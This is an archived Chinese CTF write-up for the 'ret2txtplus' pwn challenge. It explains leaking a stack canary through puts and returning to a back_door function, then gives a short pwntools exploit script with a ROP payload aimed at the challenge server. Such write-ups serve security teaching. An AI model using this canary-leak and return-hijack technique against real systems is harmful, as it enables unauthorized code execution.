---
title: 赛博协会训练营 - ret2txtplus
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/16/ret2txtp
published_at: '2023-09-16'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:4cbe31d467d5e289d2e195470c2b1bd5b2d25fee40272e18b045e26454874026
---

> **原文标题**：赛博协会训练营 - ret2txtplus
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/16/ret2txtp>
> **发布日期**：2023-09-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

from cbctf starter 2023

~~当我在想为什么题目会多一个e时我自己就多输了1个e~~

## 文件分析

下载`ret2txtp`, NX on, PIE off, Canary on, RELRO no
ghidra分析为64位程序

## 解题思路

通过溢出canary的第一个字符，可以借助puts把剩下的canary打印出来，
因为没有pie，直接返回到`back_door`即可（需要ret补rsp）

## EXPLOIT

```iseeu
from pwn import *
sh = remote(???, 10038)
sh.sendline(b'0'*0x17 + b'.') # '\n' override 1st byte of canary
sh.recvuntil(b'.\n')
data = sh.recvline()
canary = u64(b'\0' + data[:7])
sh.sendline(b'0'*0x18 + p64(canary) + b'0'*8 + p64(0x4007a6) + p64(0x400761)) # ret; back_doorAddr
sh.interactive()
```

Done.
